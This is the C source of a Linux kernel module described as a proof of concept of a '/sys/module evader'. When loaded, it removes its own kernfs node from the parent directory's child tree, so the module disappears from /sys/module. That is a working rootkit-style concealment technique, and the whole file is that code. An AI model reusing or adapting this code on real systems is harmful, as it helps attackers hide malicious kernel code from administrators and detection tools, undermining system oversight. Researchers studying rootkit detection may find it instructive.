#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/kernfs.h>
#include <linux/init.h>

MODULE_LICENSE("MIT");
MODULE_DESCRIPTION("A PoC of a /sys/module evader");

static int __init abuser_init(void) {
    printk(KERN_INFO "Loading the abuser.. check your /sys/module :)\n");
	
	struct kobject* ko = &THIS_MODULE->mkobj.kobj;
	printk(KERN_INFO "kobject name: %s\n", ko->name);

	struct kernfs_node* kfsn = ko->sd;
	struct kernfs_node* parent = kfsn->__parent;
	
	if (kernfs_type(parent) != KERNFS_DIR) {
		printk(KERN_INFO "somehow the parent isn't a directory, aborting\n");
		return 1;
	}

	struct rb_root* tree_root = &(parent->dir.children);
	rb_erase(&kfsn->rb, tree_root);

	return 0;
}

static void __exit abuser_exit(void) {}

module_init(abuser_init);
module_exit(abuser_exit);
